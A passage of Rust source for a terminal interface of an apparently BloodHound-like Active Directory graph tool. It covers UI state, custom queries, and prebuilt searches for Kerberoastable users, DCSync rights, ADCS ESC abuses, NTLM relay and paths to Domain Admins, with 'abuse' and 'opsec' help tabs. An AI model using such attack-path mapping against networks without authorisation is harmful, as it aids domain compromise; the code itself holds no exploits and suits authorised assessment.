    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum UiColumn {
    Left,
    Center,
    Right,
}

fn ui_column_label(column: UiColumn) -> &'static str {
    match column {
        UiColumn::Left => "left",
        UiColumn::Center => "center",
        UiColumn::Right => "right",
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum UiRelationshipHelpTab {
    General,
    LinuxAbuse,
    WindowsAbuse,
    Opsec,
    References,
}

impl UiRelationshipHelpTab {
    const ALL: [Self; 5] = [
        Self::General,
        Self::LinuxAbuse,
        Self::WindowsAbuse,
        Self::Opsec,
        Self::References,
    ];

    fn label(self) -> &'static str {
        match self {
            Self::General => "General",
            Self::LinuxAbuse => "LinuxAbuse",
            Self::WindowsAbuse => "Windows Abuse",
            Self::Opsec => "Opsec",
            Self::References => "References",
        }
    }

    fn key(self) -> &'static str {
        match self {
            Self::General => "general",
            Self::LinuxAbuse => "linux",
            Self::WindowsAbuse => "windows",
            Self::Opsec => "opsec",
            Self::References => "references",
        }
    }

    fn button(self) -> String {
        match self {
            Self::LinuxAbuse => "[🐧LINUX ABUSE]".to_owned(),
            Self::WindowsAbuse => "[🪟WINDOWS ABUSE]".to_owned(),
            _ => format!("[{}]", self.label().to_uppercase()),
        }
    }

    fn from_button(value: &str) -> Option<Self> {
        Self::ALL.into_iter().find(|tab| tab.button() == value)
    }
}

#[derive(Debug, Clone, Copy)]
enum UiDirectoryObjectFilter {
    Users,
    Computers,
    Groups,
}

impl UiDirectoryObjectFilter {
    const ALL: [Self; 3] = [Self::Users, Self::Computers, Self::Groups];

    fn label(self) -> &'static str {
        match self {
            Self::Users => "Users",
            Self::Computers => "Computers",
            Self::Groups => "Groups",
        }
    }

    fn matches_node(self, kind: NodeKind) -> bool {
        matches!(
            (self, kind),
            (Self::Users, NodeKind::User)
                | (Self::Computers, NodeKind::Computer)
                | (Self::Groups, NodeKind::Group)
        )
    }
}

#[derive(Debug, Clone)]
enum UiClickAction {
    DisplayOnly,
    Focus(UiFocus),
    ClearInput(UiFocus),
    OpenHelp,
    ShowEdges(NodeId),
    ShowMemberOf(NodeId),
    ShowSessions(NodeId),
    ShowMembers(NodeId),
    ToggleOwned(NodeId),
    RunQuery,
    AddCustomQuery,
    SaveCustomQuery,
    CancelCustomQuerySave,
    RunCustomQuery(usize),
    RequestDeleteCustomQuery(usize),
    ConfirmDeleteCustomQuery,
    CancelDeleteCustomQuery,
    RunBlood,
    RunPath,
    OpenInputFieldNode(UiFocus),
    OpenSuggestion(usize),
    RunPrebuilt(usize),
    OpenNode(NodeId),
    SelectNode(NodeId),
    SelectEdge(EdgeId),
    ExpandHiddenRows { row: usize, rows: Vec<UiSpanLine> },
    SelectRelationshipHelpTab(UiRelationshipHelpTab),
    ToggleColumn(UiColumn),
    ToggleOu(String),
    ToggleDirectoryObjectFilter(UiDirectoryObjectFilter),
    ToggleAllDirectoryBranches,
    InsertQueryFilter(UiQueryFilter),
}

#[derive(Debug, Clone)]
struct UiQueryFilter {
    kind: NodeKind,
    key: String,
    value: QueryLiteral,
}

#[derive(Debug, Clone)]
struct UiHitbox {
    x1: usize,
    x2: usize,
    y1: usize,
    y2: usize,
    label: String,
    action: UiClickAction,
}

impl UiHitbox {
    fn contains(&self, x: usize, y: usize) -> bool {
        x >= self.x1 && x <= self.x2 && y >= self.y1 && y <= self.y2
    }
}

#[derive(Debug, Clone)]
struct UiPanelLine {
    text: String,
    action: Option<UiClickAction>,
    spans: Vec<UiTextSpan>,
}

impl UiPanelLine {
    fn text(text: impl Into<String>) -> Self {
        Self {
            text: text.into(),
            action: None,
            spans: Vec::new(),
        }
    }

    fn clickable(text: impl Into<String>, action: UiClickAction) -> Self {
        Self {
            text: text.into(),
            action: Some(action),
            spans: Vec::new(),
        }
    }

    fn clickable_with_spans(
        text: impl Into<String>,
        action: UiClickAction,
        spans: Vec<UiTextSpan>,
    ) -> Self {
        Self {
            text: text.into(),
            action: Some(action),
            spans,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
struct UiCustomQuery {
    name: String,
    query: String,
}

#[derive(Debug, Clone)]
struct UiTextSpan {
    x1: usize,
    x2: usize,
    label: String,
    action: UiClickAction,
    color: Option<u8>,
}

#[derive(Debug, Clone)]
struct UiSpanLine {
    text: String,
    spans: Vec<UiTextSpan>,
}

#[derive(Debug, Clone)]
struct BloodRelationshipLine {
    src: NodeId,
    relationship: String,
    dst: NodeId,
    text: String,
}

#[derive(Debug, Clone)]
struct CompressedTextLines {
    lines: Vec<String>,
    hidden: BTreeMap<usize, Vec<String>>,
}

#[derive(Debug, Clone)]
enum CompressedEdgeRow {
    Edge(EdgeId),
    Summary { hidden: Vec<EdgeId> },
}

#[derive(Debug, Clone, Copy)]
struct UiStyleSpan {
    x1: usize,
    x2: usize,
    color: u8,
    button: bool,
}

#[derive(Debug, Clone, Copy)]
struct UiHelpColorMatch {
    start: usize,
    end: usize,
    color: u8,
    priority: u8,
}

#[derive(Debug, Clone)]
enum UiEvent {
    Noop,
    Key(char),
    Backspace,
    Enter,
    Escape,
    MoveCursor(i32),
    ScrollCenterPage(i32),
    Undo,
    CtrlC,
    Click { x: usize, y: usize },
    Wheel { x: usize, y: usize, delta: i32 },
}

#[derive(Debug, Clone, Copy)]
enum UiPrebuiltAction {
    MapOuStructure,
    HighValueLocations,
    DcsyncPrincipals,
    ForeignUserMembership,
    ForeignGroupMembership,
    DomainTrusts,
    PathsToUnconstrainedDelegation,
    PathsFromKerberoastableUsers,
    PathsFromOwnedPrincipals,
    PathsToDomainAdminsFromOwned,
    PathsToHighValueTargets,
    DomainAdmins,
    DangerousAcls,
    KerberoastableUsers,
    AsrepRoastableUsers,
    LocalAdminRelationships,
    SessionRelationships,
    CertificateEsc,
    DomainUsersExposure(UiDomainUsersExposure),
    PathsFromDomainUsers,
    DomainAdminSessionsOutsideDcs,
    KerberoastableHighValue,
    KerberoastableMostPrivileges,
    PathsToDomainAdmins,
    Certificate(UiCertificateSearch),
    Hygiene(UiHygieneSearch),
    Ntlm(UiNtlmSearch),
}

impl UiPrebuiltAction {
    fn section(self) -> UiPrebuiltSection {
        match self {
            Self::MapOuStructure
            | Self::HighValueLocations
            | Self::DomainTrusts
            | Self::DomainAdmins => UiPrebuiltSection::DomainInformation,
            Self::DcsyncPrincipals
            | Self::ForeignUserMembership
            | Self::ForeignGroupMembership
            | Self::DangerousAcls
            | Self::LocalAdminRelationships
            | Self::SessionRelationships
            | Self::DomainUsersExposure(_)
            | Self::DomainAdminSessionsOutsideDcs => UiPrebuiltSection::DangerousPrivileges,
            Self::KerberoastableUsers
            | Self::AsrepRoastableUsers
            | Self::KerberoastableHighValue
            | Self::KerberoastableMostPrivileges => UiPrebuiltSection::KerberosInteraction,
            Self::PathsToUnconstrainedDelegation
            | Self::PathsFromKerberoastableUsers
            | Self::PathsFromOwnedPrincipals
            | Self::PathsToDomainAdminsFromOwned
            | Self::PathsToHighValueTargets
            | Self::PathsFromDomainUsers
            | Self::PathsToDomainAdmins => UiPrebuiltSection::ShortestPaths,
            Self::CertificateEsc | Self::Certificate(_) => UiPrebuiltSection::CertificateServices,
            Self::Hygiene(_) => UiPrebuiltSection::DirectoryHygiene,
            Self::Ntlm(_) => UiPrebuiltSection::NtlmRelay,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum UiPrebuiltSection {
    DomainInformation,
    DangerousPrivileges,
    KerberosInteraction,
    ShortestPaths,
    CertificateServices,
    DirectoryHygiene,
    NtlmRelay,
}

impl UiPrebuiltSection {
    const ALL: [Self; 7] = [
        Self::DomainInformation,
        Self::DangerousPrivileges,
        Self::KerberosInteraction,
        Self::ShortestPaths,
        Self::CertificateServices,
        Self::DirectoryHygiene,
        Self::NtlmRelay,
    ];

    fn title(self) -> &'static str {
        match self {
            Self::DomainInformation => "DOMAIN INFORMATION",
            Self::DangerousPrivileges => "DANGEROUS PRIVILEGES",
            Self::KerberosInteraction => "KERBEROS INTERACTION",
            Self::ShortestPaths => "SHORTEST PATHS",
            Self::CertificateServices => "ACTIVE DIRECTORY CERTIFICATE SERVICES",
            Self::DirectoryHygiene => "ACTIVE DIRECTORY HYGIENE",
            Self::NtlmRelay => "NTLM RELAY ATTACKS",
        }
    }

    fn is_title(value: &str) -> bool {
        Self::ALL.iter().any(|section| section.title() == value)
    }
}

#[derive(Debug, Clone, Copy)]
enum UiDomainUsersExposure {
    LocalAdmin,
    ReadLaps,
    RdpWorkstations,
    RdpServers,
    DangerousPrivileges,
}

#[derive(Debug, Clone, Copy)]
enum UiCertificateSearch {
    PkiHierarchy,
    PublishedEnrollment,
    Esc1Enrollment,
    Esc2Enrollment,
    EnrollmentAgentEnrollment,
    NoSecurityExtensionEnrollment,
    UserSpecifiedSanEnrollment,
    CaManagers,
    DcWeakBinding,
    DcUpnMapping,
    IssuancePolicyPermissions,
    OidGroupLinkEnrollment,
}

#[derive(Debug, Clone, Copy)]
enum UiHygieneSearch {
    InactiveHighValue,
    HighValueNoSmartCard,
    MachineAccountQuota,
    SmartCardPasswordNeverExpires,
    AbusableCrossForestTrusts,
    UnsupportedOperatingSystems,
    PasswordNotRequired,
    PasswordOlderThanOneYear,
    NestedHighValueGroups,
    DisabledHighValue,
    ReversibleEncryption,
    DesOnly,
    WeakKerberosEncryption,
    HighValuePasswordNeverExpires,
}

#[derive(Debug, Clone, Copy)]
enum UiNtlmSearch {
    CoerceAndRelayEdges,
    Esc8EnterpriseCas,
    ProtectedUsersComputers,
    DcsRelayToLdap,
    WebClientRunning,
    InboundSmbSigningNotRequired,
}

#[derive(Debug, Clone, Copy)]
struct UiPrebuiltSearch {
    title: &'static str,
    description: &'static str,
    query: &'static str,
    action: UiPrebuiltAction,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct UiStats {
    rows: usize,
    nodes: usize,
    edges: usize,
    paths: usize,
    users: usize,
    groups: usize,
    computers: usize,
    ous: usize,
    domains: usize,
}

impl UiStats {
    fn add_node(&mut self, graph: &Graph, id: NodeId) {
        if let Some(node) = graph.node(id) {
            self.nodes += 1;
            match node.kind {
                NodeKind::User => self.users += 1,
                NodeKind::Group => self.groups += 1,
                NodeKind::Computer => self.computers += 1,
                NodeKind::OU => self.ous += 1,
                NodeKind::Domain => self.domains += 1,
                _ => {}
            }
        }
    }

    fn describe(&self) -> String {
        format!(
            "rows={} nodes={} users={} groups={} computers={} ous={} domains={} edges={} paths={}",
            self.rows,
            self.nodes,
            self.users,
            self.groups,
            self.computers,
            self.ous,
            self.domains,
            self.edges,
            self.paths
        )
    }
}

#[derive(Debug, Clone)]
struct UiOuRow {
    dn: String,
}

#[derive(Debug, Clone)]
struct UiState {
    query: String,
    custom_queries: Vec<UiCustomQuery>,
    custom_queries_path: PathBuf,
    pending_custom_query: Option<String>,
    custom_query_name: String,
    custom_query_name_cursor: usize,
    pending_custom_query_delete: Option<usize>,
    search: String,
    path_from: String,
    path_to: String,
    query_cursor: usize,
    search_cursor: usize,
    path_from_cursor: usize,
    path_to_cursor: usize,
    focus: Option<UiFocus>,
    terminal_width: usize,
    terminal_height: usize,
    suggestions: Vec<NodeId>,
    selected: Option<NodeId>,
    selected_edge: Option<EdgeId>,
    relationship_help_tab: UiRelationshipHelpTab,
    expanded_column: Option<UiColumn>,
    center_title: String,
    center_lines: Vec<String>,
    center_clicks: BTreeMap<usize, UiClickAction>,
    center_spans: BTreeMap<usize, Vec<UiTextSpan>>,
    center_stats: UiStats,
    center_offset: usize,
    left_offset: usize,
    right_offset: usize,
    expanded_ous: BTreeSet<String>,
    directory_users_visible: bool,
    directory_computers_visible: bool,
    directory_groups_visible: bool,
    owned_nodes: BTreeSet<NodeId>,
    ou_initialized: bool,
    ou_rows: Vec<UiOuRow>,
    hitboxes: Vec<UiHitbox>,
    message: String,
    clicked_line: String,
    previous_window: Option<Box<UiState>>,
}

impl UiState {
    fn new() -> Self {
        let (terminal_width, terminal_height) = terminal_size();
        let query = UI_DEFAULT_QUERY.to_owned();
        let query_cursor = ui_char_count(&query);
        Self {
            query,
            custom_queries: Vec::new(),
            custom_queries_path: ui_custom_queries_config_path(),
            pending_custom_query: None,
            custom_query_name: String::new(),
            custom_query_name_cursor: 0,
            pending_custom_query_delete: None,
            search: String::new(),
            path_from: String::new(),
            path_to: String::new(),
            query_cursor,
            search_cursor: 0,
            path_from_cursor: 0,
            path_to_cursor: 0,
            focus: None,
            terminal_width,
            terminal_height,
            suggestions: Vec::new(),
            selected: None,
            selected_edge: None,
            relationship_help_tab: UiRelationshipHelpTab::General,
            expanded_column: None,
            center_title: "Welcome".to_owned(),
            center_lines: ui_help_lines(),
            center_clicks: BTreeMap::new(),
            center_spans: BTreeMap::new(),
            center_stats: UiStats::default(),
            center_offset: 0,
            left_offset: 0,
            right_offset: 0,
            expanded_ous: BTreeSet::new(),
            directory_users_visible: true,
            directory_computers_visible: true,
            directory_groups_visible: true,
            owned_nodes: BTreeSet::new(),
            ou_initialized: false,
            ou_rows: Vec::new(),
            hitboxes: Vec::new(),
            message: String::new(),
            clicked_line: String::new(),
            previous_window: None,
        }
    }

    fn remember_window(&mut self) {
        let mut previous = self.clone();
        previous.previous_window = None;
        self.previous_window = Some(Box::new(previous));
    }

    fn restore_previous_window(&mut self) -> bool {
        let Some(previous) = self.previous_window.take() else {
            return false;
        };
        *self = *previous;
        self.previous_window = None;
        self.hitboxes.clear();
        self.message = "returned to previous view".to_owned();
        true
    }

    fn directory_object_filter_enabled(&self, filter: UiDirectoryObjectFilter) -> bool {
        match filter {
            UiDirectoryObjectFilter::Users => self.directory_users_visible,
            UiDirectoryObjectFilter::Computers => self.directory_computers_visible,
            UiDirectoryObjectFilter::Groups => self.directory_groups_visible,
        }
    }

    fn toggle_directory_object_filter(&mut self, filter: UiDirectoryObjectFilter) {
        match filter {
            UiDirectoryObjectFilter::Users => {
                self.directory_users_visible = !self.directory_users_visible
            }
            UiDirectoryObjectFilter::Computers => {
                self.directory_computers_visible = !self.directory_computers_visible
            }
            UiDirectoryObjectFilter::Groups => {
                self.directory_groups_visible = !self.directory_groups_visible
            }
        }
    }

    fn set_center(&mut self, title: impl Into<String>, lines: Vec<String>, mut stats: UiStats) {
        self.selected_edge = None;
        self.right_offset = 0;
        self.center_title = title.into();
        self.center_lines = if lines.is_empty() {
            vec!["No entries found".to_owned()]
        } else {
            lines
        };
        stats.rows = self.center_lines.len();
        self.center_stats = stats;
        self.center_offset = 0;
        self.center_clicks.clear();
        self.center_spans.clear();
    }

    fn refresh_terminal_size_if_changed(&mut self) -> bool {
        let (width, height) = terminal_size();
        if width != self.terminal_width || height != self.terminal_height {
            self.terminal_width = width;
            self.terminal_height = height;
            self.left_offset = 0;
            self.right_offset = 0;
            self.center_offset = self
                .center_offset
                .min(self.center_lines.len().saturating_sub(1));
            self.message = format!("terminal resized: {width}x{height}");
            true
        } else {
            false
        }
    }
}

fn custom_queries_config_for_home(home: &Path) -> PathBuf {
    home.join(DEFAULT_CACHE_DIRECTORY)
        .join(CUSTOM_QUERIES_CONFIG_NAME)
}

fn ui_custom_queries_config_path() -> PathBuf {
    user_home_dir()
        .map(|home| custom_queries_config_for_home(&home))
        .unwrap_or_else(|| PathBuf::from(CUSTOM_QUERIES_CONFIG_NAME))
}

fn ui_legacy_custom_queries_config_path() -> Option<PathBuf> {
    if cfg!(windows) {
        if let Some(app_data) = std::env::var_os("APPDATA") {
            return Some(
                PathBuf::from(app_data)
                    .join("ArtBlood")
                    .join(CUSTOM_QUERIES_CONFIG_NAME),
            );
        }
    } else if let Some(config_home) = std::env::var_os("XDG_CONFIG_HOME") {
        return Some(
            PathBuf::from(config_home)
                .join("artblood")
                .join(CUSTOM_QUERIES_CONFIG_NAME),
        );
    } else if let Some(home) = std::env::var_os("HOME") {
        return Some(
            PathBuf::from(home)
                .join(".config")
                .join("artblood")
                .join(CUSTOM_QUERIES_CONFIG_NAME),
        );
    }

    None
}

fn ui_load_custom_queries(path: &Path) -> Result<Vec<UiCustomQuery>> {
    if !path.exists() {
        return Ok(Vec::new());
    }
    let contents = fs::read_to_string(path)
        .with_context(|| format!("could not read custom query config {}", path.display()))?;
    serde_json::from_str(&contents)
        .with_context(|| format!("could not parse custom query config {}", path.display()))
}

fn ui_load_custom_queries_with_legacy_migration(
    path: &Path,
    legacy_path: Option<&Path>,
) -> Result<Vec<UiCustomQuery>> {
    if path.exists() {
        return ui_load_custom_queries(path);
    }
    let Some(legacy_path) = legacy_path.filter(|legacy| legacy.exists() && *legacy != path) else {
        return Ok(Vec::new());
    };
    let queries = ui_load_custom_queries(legacy_path)?;
    ui_save_custom_queries(path, &queries)?;
    Ok(queries)
}

fn ui_save_custom_queries(path: &Path, queries: &[UiCustomQuery]) -> Result<()> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).with_context(|| {
            format!(
                "could not create custom query config directory {}",
                parent.display()
            )
        })?;
    }
    let contents =
        serde_json::to_string_pretty(queries).context("could not serialize custom query config")?;
    fs::write(path, format!("{contents}\n"))
        .with_context(|| format!("could not write custom query config {}", path.display()))
}

fn ui_start_custom_query_save(state: &mut UiState) {
    let query = state.query.trim();
    if query.is_empty() {
        state.message = "cannot save an empty query".to_owned();
        return;
    }
    state.pending_custom_query = Some(state.query.clone());
    state.custom_query_name.clear();
    state.custom_query_name_cursor = 0;
    state.focus = Some(UiFocus::CustomQueryName);
    state.message = "enter a name for the custom query".to_owned();
}

fn ui_cancel_custom_query_save(state: &mut UiState) {
    state.pending_custom_query = None;
    state.custom_query_name.clear();
    state.custom_query_name_cursor = 0;
    state.focus = None;
    state.message = "custom query save cancelled".to_owned();
}

fn ui_save_pending_custom_query(state: &mut UiState) -> Result<()> {
    let Some(query) = state.pending_custom_query.clone() else {
        state.message = "no custom query is waiting to be saved".to_owned();
        return Ok(());
    };
    let name = state.custom_query_name.trim();
    if name.is_empty() {
        state.focus = Some(UiFocus::CustomQueryName);
        state.message = "custom query name cannot be empty".to_owned();
        return Ok(());
    }

    let entry = UiCustomQuery {
        name: name.to_owned(),
        query,
    };
    let mut updated = state.custom_queries.clone();
    updated.push(entry.clone());
    ui_save_custom_queries(&state.custom_queries_path, &updated)?;
    state.custom_queries = updated;
    state.pending_custom_query = None;
    state.custom_query_name.clear();
    state.custom_query_name_cursor = 0;
    state.focus = None;
    state.message = format!("saved custom query {}", entry.name);
    Ok(())
}

fn ui_show_custom_query_delete_confirmation(state: &mut UiState) {
    let Some(index) = state.pending_custom_query_delete else {
        return;
    };
    let Some(entry) = state.custom_queries.get(index) else {
        state.pending_custom_query_delete = None;
        state.message = "custom query no longer exists".to_owned();
        return;
    };
    state.set_center(
        "Delete Custom Query",
        vec![
            "Are you sure you want to delete this query?".to_owned(),
            format!("Name: {}", entry.name),
            String::new(),
            "[YES]".to_owned(),
            "[NO]".to_owned(),
        ],
        UiStats::default(),
    );
    state
        .center_clicks
        .insert(3, UiClickAction::ConfirmDeleteCustomQuery);
    state
        .center_clicks
        .insert(4, UiClickAction::CancelDeleteCustomQuery);
}

fn ui_cancel_custom_query_delete(state: &mut UiState) {
    state.pending_custom_query_delete = None;
    if state.restore_previous_window() {
        state.message = "custom query deletion cancelled".to_owned();
    } else {
        state.message = "custom query deletion cancelled".to_owned();
        state.set_center(
            "Custom Queries",
            state
                .custom_queries
                .iter()
                .map(|entry| entry.name.clone())
                .collect(),
            UiStats::default(),
        );
    }
}

fn ui_confirm_custom_query_delete(state: &mut UiState) -> Result<()> {
    let Some(index) = state.pending_custom_query_delete else {
        state.message = "no custom query is waiting to be deleted".to_owned();
        return Ok(());
    };
    let Some(entry) = state.custom_queries.get(index).cloned() else {
        state.pending_custom_query_delete = None;
        state.message = "custom query no longer exists".to_owned();
        return Ok(());
    };
    let mut updated = state.custom_queries.clone();
    updated.remove(index);
    ui_save_custom_queries(&state.custom_queries_path, &updated)?;
    state.custom_queries = updated;
    state.pending_custom_query_delete = None;
    state.previous_window = None;
    state.message = format!("deleted custom query {}", entry.name);
    state.set_center(
        "Custom Queries",
        state
            .custom_queries
            .iter()
            .map(|item| item.name.clone())
            .collect(),
        UiStats::default(),
    );
    Ok(())
}

fn run_ui(graph: &mut Graph, cache: &PathBuf) -> Result<()> {
    let mut state = UiState::new();
    let legacy_custom_queries_path = ui_legacy_custom_queries_config_path();
    match ui_load_custom_queries_with_legacy_migration(
        &state.custom_queries_path,
        legacy_custom_queries_path.as_deref(),
    ) {
        Ok(queries) => state.custom_queries = queries,
        Err(error) => state.message = format!("custom query config unavailable: {error}"),
    }
    state.owned_nodes = graph.bitmap("owned").iter().collect();
    state.center_stats.rows = state.center_lines.len();
    let terminal = UiTerminalGuard::enter()?;

    if terminal.raw_enabled {
        let mut needs_render = true;
        loop {
            if needs_render {
                render_ui(graph, &mut state)?;
                needs_render = false;
            }
            match read_ui_event()? {
                UiEvent::Noop => {
                    if state.refresh_terminal_size_if_changed() {
                        needs_render = true;
                    }
                }
                UiEvent::CtrlC => break,
                event => {
                    match handle_ui_event(graph, cache, &mut state, event) {
                        Ok(true) => break,
                        Ok(false) => {}
                        Err(error) => ui_set_error(&mut state, error),
                    }
                    needs_render = true;
                }
            }
        }
    } else {
        loop {
            render_ui(graph, &mut state)?;
            print!("ui> ");
            io::stdout().flush()?;
            let mut input = String::new();
            if io::stdin().read_line(&mut input)? == 0 {
                break;
            }
            let input = input.trim();
            if input.is_empty() {
                continue;
            }
            match handle_ui_command(graph, &mut state, input) {
                Ok(true) => break,
                Ok(false) => {}
                Err(error) => ui_set_error(&mut state, error),
            }
        }
    }

    Ok(())
}

struct UiTerminalGuard {
    raw_enabled: bool,
}

impl UiTerminalGuard {
    fn enter() -> Result<Self> {
        let raw_enabled = set_ui_raw_mode(true);
        print!(
            "\x1b[?1049h{}{}\x1b[2J\x1b[H\x1b[?1000h\x1b[?1002h\x1b[?1006h\x1b[?25l",
            UI_ANSI_BG_BLACK,
            ui_ansi_fg(UI_COLOR_DEFAULT)
        );
        io::stdout().flush()?;
        Ok(Self { raw_enabled })
    }
}

impl Drop for UiTerminalGuard {
    fn drop(&mut self) {
        let _ = set_ui_raw_mode(false);
        print!("{UI_ANSI_RESET}\x1b[?1006l\x1b[?1002l\x1b[?1000l\x1b[?25h\x1b[?1049l");
        let _ = io::stdout().flush();
    }
}

fn set_ui_raw_mode(enable: bool) -> bool {
    if cfg!(windows) {
        return false;
    }
    let command = if enable {
        "stty raw -echo opost onlcr min 0 time 1"
    } else {
        "stty sane"
    };
    Command::new("sh")
        .arg("-c")
        .arg(command)
        .status()
        .map(|status| status.success())
        .unwrap_or(false)
}

fn handle_ui_command(graph: &Graph, state: &mut UiState, input: &str) -> Result<bool> {
    let split_at = input.find(char::is_whitespace);
    let (command, rest) = if let Some(idx) = split_at {
        (&input[..idx], input[idx..].trim())
    } else {
        (input, "")
    };
    match command.to_ascii_lowercase().as_str() {
        "quit" | "exit" => Ok(true),
        "help" | "?" => {
            ui_open_help(state);
            Ok(false)
        }
        "search" | "s" => {
            ui_search(graph, state, rest)?;
            Ok(false)
        }
        "open" | "select" | "o" => {
            let id = ui_resolve_selection(graph, state, rest)?;
            ui_open_node(graph, state, id)?;
            Ok(false)
        }
        "from" => {
            state.path_from = rest.to_owned();
            Ok(false)
        }
        "to" => {
            state.path_to = rest.to_owned();
            Ok(false)
        }
        "path" => {
            ui_run_path(graph, state, rest)?;
            Ok(false)
        }
        "query" | "cypher" => {
            let query = if rest.is_empty() {
                state.query.clone()
            } else {
                rest.to_owned()
            };
            ui_run_query(graph, state, &query)?;
            Ok(false)
        }
        "blood" => {
            ui_set_generated_blood_report(graph, state)?;
            Ok(false)
        }
        "pb" | "prebuilt" | "pre-built" => {
            ui_run_prebuilt(graph, state, rest)?;
            Ok(false)
        }
        "ou" => {
            if rest.is_empty() {
                ui_map_ou_structure(graph, state);
            } else {
                ui_toggle_ou(graph, state, rest)?;
            }
            Ok(false)
        }
        "stats" => {
            let text = format_stats(&stats_view(graph, true, true), OutputFormat::Table)?;
            state.set_center(
                "Graph Statistics",
                ui_lines_from_text(&text),
                UiStats::default(),
            );
            Ok(false)
        }
        "next" | "n" => {
            state.center_offset = state
                .center_offset
                .saturating_add(UI_PAGE_STEP)
                .min(state.center_lines.len().saturating_sub(1));
            Ok(false)
        }
        "prev" | "p" => {
            state.center_offset = state.center_offset.saturating_sub(UI_PAGE_STEP);
            Ok(false)
        }
        "top" => {
            state.center_offset = 0;
            Ok(false)
        }
        _ => {
            ui_search(graph, state, input)?;
            Ok(false)
        }
    }
}

fn handle_ui_event(
    graph: &mut Graph,
    cache: &PathBuf,
    state: &mut UiState,
    event: UiEvent,
) -> Result<bool> {
    match event {
        UiEvent::Noop => {}
        UiEvent::CtrlC => return Ok(true),
        UiEvent::Undo => {
            if !state.restore_previous_window() {
                state.message = "no previous view".to_owned();
            }
        }
        UiEvent::Escape => {
            if state.pending_custom_query_delete.is_some() {
                ui_cancel_custom_query_delete(state);
            } else if state.pending_custom_query.is_some() {
                ui_cancel_custom_query_save(state);
            } else {
                state.focus = None;
                state.message = "focus cleared".to_owned();
            }
        }
        UiEvent::MoveCursor(delta) => {
            ui_move_input_cursor(state, delta);
        }
        UiEvent::ScrollCenterPage(delta) => {
            let amount = ui_center_page_size(state);
            state.center_offset = ui_scrolled_offset(
                state.center_offset,
                amount,
                delta > 0,
                state.center_lines.len(),
            );
        }
        UiEvent::Enter => {
            handle_ui_enter(graph, state)?;
        }
        UiEvent::Backspace => {
            handle_ui_text_edit(graph, state, None, true)?;
        }
        UiEvent::Key(ch) => {
            if ch == 'q' && state.focus.is_none() {
                return Ok(true);
            }
            if ch == 'h' && state.focus.is_none() {
                state.remember_window();
                ui_open_help(state);
                return Ok(false);
            }
            if ch == 'r' && state.focus.is_none() {
                ui_refresh_terminal_size(state);
                return Ok(false);
            }
            handle_ui_text_edit(graph, state, Some(ch), false)?;
        }
        UiEvent::Click { x, y } => {
            handle_ui_click(graph, cache, state, x, y)?;
        }
        UiEvent::Wheel { x, y, delta } => {
            handle_ui_scroll(graph, state, ui_column_at(state, x, y), delta);
        }
    }
    Ok(false)
}

fn handle_ui_enter(graph: &Graph, state: &mut UiState) -> Result<()> {
    let changes_window = matches!(state.focus, Some(UiFocus::Query | UiFocus::Search))
        || matches!(state.focus, Some(UiFocus::PathFrom | UiFocus::PathTo))
            && !state.path_from.is_empty()
            && !state.path_to.is_empty();
    if changes_window {
        state.remember_window();
    }
    match state.focus {
        Some(UiFocus::Query) => {
            let query = state.query.clone();
            ui_run_query(graph, state, &query)?;
            state.message = "query executed".to_owned();
        }
        Some(UiFocus::CustomQueryName) => {
            ui_save_pending_custom_query(state)?;
        }
        Some(UiFocus::Search) => {
            if let Some(id) = state.suggestions.first().copied() {
                ui_open_node(graph, state, id)?;
            } else {
                let search = state.search.clone();
                ui_search(graph, state, &search)?;
            }
        }
        Some(UiFocus::PathFrom | UiFocus::PathTo)
            if !state.path_from.is_empty() && !state.path_to.is_empty() =>
        {
            ui_run_path(graph, state, "")?;
        }
        Some(UiFocus::PathFrom | UiFocus::PathTo) => {}
        None => {}
    }
    Ok(())
}

fn handle_ui_text_edit(
    graph: &Graph,
    state: &mut UiState,
    ch: Option<char>,
    backspace: bool,
) -> Result<()> {
    let Some(focus) = state.focus else {
        return Ok(());
    };
    match focus {
        UiFocus::Query => {
            if backspace {
                ui_backspace_at_cursor(&mut state.query, &mut state.query_cursor);
            } else if let Some(ch) = ch {
                ui_insert_at_cursor(&mut state.query, &mut state.query_cursor, ch);
            }
        }
        UiFocus::CustomQueryName => {
            if backspace {
                ui_backspace_at_cursor(
                    &mut state.custom_query_name,
                    &mut state.custom_query_name_cursor,
                );
            } else if let Some(ch) = ch {
                ui_insert_at_cursor(
                    &mut state.custom_query_name,
                    &mut state.custom_query_name_cursor,
                    ch,
                );
            }
        }
        UiFocus::Search => {
            if backspace {
                ui_backspace_at_cursor(&mut state.search, &mut state.search_cursor);
            } else if let Some(ch) = ch {
                ui_insert_at_cursor(&mut state.search, &mut state.search_cursor, ch);
            }
            let search = state.search.clone();
            ui_search(graph, state, &search)?;
            state.focus = Some(UiFocus::Search);
        }
        UiFocus::PathFrom => {
            if backspace {
                ui_backspace_at_cursor(&mut state.path_from, &mut state.path_from_cursor);
            } else if let Some(ch) = ch {
                ui_insert_at_cursor(&mut state.path_from, &mut state.path_from_cursor, ch);
            }
            state.suggestions = ui_search_suggestions(graph, &state.path_from, 20);
            state.message = "path source updated".to_owned();
        }
        UiFocus::PathTo => {
            if backspace {
                ui_backspace_at_cursor(&mut state.path_to, &mut state.path_to_cursor);
            } else if let Some(ch) = ch {
                ui_insert_at_cursor(&mut state.path_to, &mut state.path_to_cursor, ch);
            }
            state.suggestions = ui_search_suggestions(graph, &state.path_to, 20);
            state.message = "path target updated".to_owned();
        }
    }
    Ok(())
}

fn handle_ui_click(
    graph: &mut Graph,
    cache: &PathBuf,
    state: &mut UiState,
    x: usize,
    y: usize,
) -> Result<()> {
    let Some(hitbox) = state
        .hitboxes
        .iter()
        .rev()
        .find(|hitbox| hitbox.contains(x, y))
        .cloned()
    else {
        state.focus = None;
        return Ok(());
    };
    let action = hitbox.action;
    let center_offset = state.center_offset;
    let preserve_center_offset = matches!(
        &action,
        UiClickAction::ToggleOu(_)
            | UiClickAction::ToggleDirectoryObjectFilter(_)
            | UiClickAction::ToggleAllDirectoryBranches
    );
    if ui_click_action_changes_window(state, &action) {
        state.remember_window();
    }
    state.clicked_line = hitbox.label;
    match action {
        UiClickAction::DisplayOnly => {}
        UiClickAction::Focus(focus) => {
            state.focus = Some(focus);
            ui_clamp_input_cursor(state, focus);
            state.message = format!("focused {}", focus.label());
        }
